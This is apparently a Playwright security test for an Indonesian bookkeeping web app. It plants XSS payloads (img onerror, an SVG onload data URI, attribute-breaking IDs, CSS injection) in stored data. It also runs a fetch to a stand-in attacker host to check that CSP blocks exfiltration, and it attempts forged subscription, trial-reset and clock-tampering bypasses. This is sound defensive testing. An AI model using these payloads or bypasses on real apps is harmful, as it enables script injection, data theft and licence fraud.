// Tes keamanan 04-12 n: data dari cadangan/import/HP lain tidak bisa menyisipkan kode ke tampilan,
// daftar usaha divalidasi, CSP membatasi koneksi keluar, PDF dibuka tanpa eval.
const { chromium } = require('playwright');
const path = require('path');
const fs = require('fs');
const ROOT = path.resolve(__dirname, '..');
const APP = 'https://bisnisku.test/index.html';
const serve = route => { const u = new URL(route.request().url()), f = path.join(ROOT, decodeURIComponent(u.pathname)); if (!f.startsWith(ROOT) || !fs.existsSync(f)) return route.fulfill({ status: 404, body: '' }); const ty = { '.html': 'text/html', '.woff2': 'font/woff2', '.png': 'image/png', '.js': 'text/javascript', '.wav': 'audio/wav' }[path.extname(f)] || 'application/octet-stream'; return route.fulfill({ path: f, contentType: ty }) };
const errors = [];
function ok(c, m) { if (!c) throw new Error('GAGAL: ' + m); console.log('  ok  ' + m); }
const X = '<img src=x onerror="window.__xss=(window.__xss||0)+1">';
(async () => {
  const b = await chromium.launch();
  const p = await b.newPage({ viewport: { width: 390, height: 844 } });
  p.on('pageerror', e => errors.push(e.message)); p.on('dialog', d => d.dismiss());
  await p.route('https://bisnisku.test/**', serve);
  await p.addInitScript(([X]) => {
    localStorage.setItem('bisnisku-r1', '1');
    // data "cadangan" jahat yang dikirim orang lain / dari HP karyawan
    const evil = { onb: 1, prof: { name: 'Toko ' + X, photo: 'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+' }, days: {}, sa: {}, man: {},
      prod: [{ id: 'p1', name: 'Kopi ' + X, price: 1000, img: "data:image/png;base64,AAAA') ;background:url(x" }, { id: 'p2"><img src=x onerror=window.__xss=9>', name: 'B', price: 1 }],
      cols: [{ id: 'omset', name: 'Omset ' + X, type: 'in', daily: true }, { id: 'modal', name: 'Modal ' + X, type: 'out', daily: true }],
      bahan: [{ id: 'b1', name: 'Gula ' + X, unit: 'kg' + X }], debts: [{ id: 'd1', name: 'Budi ' + X, amt: 1000 }] };
    const k = new Date(), dk = k.getFullYear() + '-' + String(k.getMonth() + 1).padStart(2, '0') + '-' + String(k.getDate()).padStart(2, '0');
    evil.days[dk] = { omset: 100000, modal: 90000 };
    localStorage.setItem('laporan-lapak-v2', JSON.stringify(evil));
    localStorage.setItem('bisnisku-akun', JSON.stringify([{ id: 'utama', name: 'Usaha ' + X }, { id: 'x"><img src=x onerror=window.__xss=7>', name: 'jahat' }]));
  }, [X]);
  await p.goto(APP); await p.waitForTimeout(2500);
  for (const js of ["tab(0);renDash()", "tab(1)", "tab(5)", "tab(3)", "openAcc()", "tab(4);openSub('prof')", "botOpen&&botOpen()", "tab(3);try{seg(4)}catch(e){}", "tab(4);openSub('tg')"]) {
    try { await p.evaluate(js) } catch (e) { }
    await p.waitForTimeout(400);
  }
  ok(await p.evaluate(() => !window.__xss), 'nama produk/kolom/usaha berisi kode tidak dijalankan di semua layar');
  const st = await p.evaluate(() => ({ nm: db.prof.name, ph: db.prof.photo, p0: db.prod[0].name, img: db.prod[0].img, ids: db.prod.map(x => x.id), col: db.cols[0].name, acc: accList().map(a => a.id) }));
  ok(!/[<>"]/.test(st.nm + st.p0 + st.col) && /‹img/.test(st.p0), 'karakter HTML diganti tanda aman, teks tetap terbaca');
  ok(st.ph === '' && st.img === '', 'gambar palsu (SVG berisi kode, data rusak) dibuang');
  ok(st.acc.length === 1 && st.acc[0] === 'utama', 'daftar usaha: ID jahat dibuang');
  ok(await p.evaluate(() => { const m = document.querySelector('meta[http-equiv="Content-Security-Policy"]'); return !!m && /connect-src 'self'[^;]*workers\.dev/.test(m.content) && /object-src 'none'/.test(m.content) && /frame-src 'none'/.test(m.content) }), 'CSP: koneksi keluar hanya ke server yang dikenal, tanpa frame/plugin');
  const blocked = await p.evaluate(() => fetch('https://penyerang.example/curi?d=1').then(() => false, () => true));
  ok(blocked, 'kirim data ke server asing diblokir');
  ok(await p.evaluate(() => /isEvalSupported:false/.test(document.documentElement.innerHTML)), 'PDF dibuka tanpa eval (celah pdf.js CVE-2024-4367)');
  // simpan ulang tetap bersih (data dari HP karyawan)
  await p.evaluate(X => { db.prod[0].name = 'Teh ' + X; save() }, X);
  ok(await p.evaluate(() => !/[<>]/.test(JSON.parse(lsRead(accKey(Store.active()))).prod[0].name)), 'data yang disimpan selalu bersih');
  // --- temuan audit luar ---
  ok(await p.evaluate(() => { db.prof.photo = 'https://penyerang.example/x.png'; db.prod[0].img = "data:image/png;base64,AAAA');background:url(https://x"; save(); return db.prof.photo === '' && db.prod[0].img === '' }), 'foto berupa link luar / sisipan CSS dibuang (tidak bisa melacak IP)');
  ok(await p.evaluate(() => /img-src 'self' data: blob: https:\/\/\*\.googleusercontent\.com;/.test(document.querySelector('meta[http-equiv="Content-Security-Policy"]').content)), 'gambar dari internet hanya foto akun Google');
  // status langganan palsu tidak dipercaya walau sesaat
  ok(await p.evaluate(() => { PAY_ENFORCE = true; db.trialA = 1; lss('bisnisku-trialA', '1'); lss('bisnisku-ent', JSON.stringify({ p: 'max', ent: JSON.stringify({ v: 1, a: acctId(), p: 'max', e: Date.now() + 9e9 }), sig: '00'.repeat(64), t: Date.now() })); ENT_CHK = { raw: null, ok: null }; return plan() }) === 'free', 'status Max palsu ditolak sejak detik pertama (tidak ada celah sesaat)');
  await p.waitForTimeout(400);
  ok(await p.evaluate(() => plan() === 'free' && !localStorage.getItem('bisnisku-ent')), 'status palsu dihapus setelah dicek');
  // masa coba: hapus data aplikasi / mundurkan jam tidak mengulang
  ok(await p.evaluate(() => { lss('bisnisku-trialA', null); db.trialA = 0; window.BisnisAndroid = Object.assign(window.BisnisAndroid || {}, { installTime: () => Date.now() - 20 * 864e5 }); return trialLeft() }) === 0, 'hapus data aplikasi tidak mengulang masa coba (waktu pasang dari Android)');
  await p.evaluate(() => { PAY_ENFORCE = false; delete window.BisnisAndroid.installTime });
  ok(await p.evaluate(() => { const realNow = Date.now; db.tmax = realNow() + 30 * 864e5; const r = nowSafe() >= db.tmax; return r }), 'jam HP dimundurkan setelah hapus data: waktu terakhir dari data (Drive) tetap dipakai');
  await p.evaluate(() => { delete db.tmax });
  // PIN salah: ubah jam HP tidak mempercepat masa tunggu
  const lk = await p.evaluate(() => { let up = 1e6; window.BisnisAndroid = Object.assign(window.BisnisAndroid || {}, { upMs: () => up }); localStorage.removeItem('bisnisku-pinf'); for (let i = 0; i < 6; i++) pinFail(); const a = pinLockLeft(); const realNow = Date.now; Date.now = () => realNow() + 3600e3; const b = pinLockLeft(); up += 30e3; const c = pinLockLeft(); Date.now = realNow; up += 40e3; const d = pinLockLeft(); return [a, b, c, d] });
  ok(lk[0] === 60 && lk[1] === 60 && lk[2] === 30 && lk[3] === 0, 'masa tunggu PIN salah tidak bisa dipercepat dengan memajukan jam HP (' + lk.join(',') + ')');
  // mode karyawan + laba disembunyikan
  await p.evaluate(() => { const o = { h: 'p2$00$00', len: 4, hide: true, t: Date.now() }; ownPut(o); lss('bisnisku-ownm', null); db.days[todayK()] = { omset: 500000, modal: 200000 }; save(); tab(1) }); await p.waitForTimeout(400);
  const tb = await p.evaluate(() => ({ t: document.getElementById('tb').innerText, k: document.getElementById('k1').innerText, bk: document.getElementById('bk').value }));
  ok(/••••/.test(tb.t) && !/300\.000/.test(tb.t) && /Tersembunyi/.test(tb.k) && !/300\.000/.test(tb.k), 'mode karyawan: laba/margin di tabel & ringkasan disembunyikan');
  await p.evaluate(() => { tab(2) }); await p.waitForTimeout(300);
  ok(await p.evaluate(() => document.getElementById('bk').value === '' && /Tersembunyi/.test(document.getElementById('k2').innerText)), 'mode karyawan: salinan seluruh data tidak ditampilkan, net profit disembunyikan');
  await p.evaluate(() => { tab(4); openSub('bk') }); await p.waitForTimeout(300);
  await p.evaluate(() => document.getElementById('salin').click()); await p.waitForTimeout(300);
  ok(await p.evaluate(() => !document.getElementById('lock').hidden && document.getElementById('bk').value === ''), 'mode karyawan: salin cadangan minta PIN pemilik');
  await p.evaluate(() => { OWN.g = null; lockHide(); while (closeSub()); tab(1) });
  await p.evaluate(() => document.getElementById('exp1').click()); await p.waitForTimeout(300);
  ok(await p.evaluate(() => !document.getElementById('lock').hidden), 'mode karyawan: unduh laporan berisi laba minta PIN pemilik');
  await p.evaluate(() => { OWN.g = null; lockHide(); ownPut({ off: 1 }) });
  ok(!errors.length, 'tanpa error halaman' + (errors.length ? ': ' + errors.join(' | ') : ''));
  console.log('SEMUA TES KEAMANAN DATA LULUS'); await b.close();
})().catch(e => { console.error(e.message); process.exit(1) });
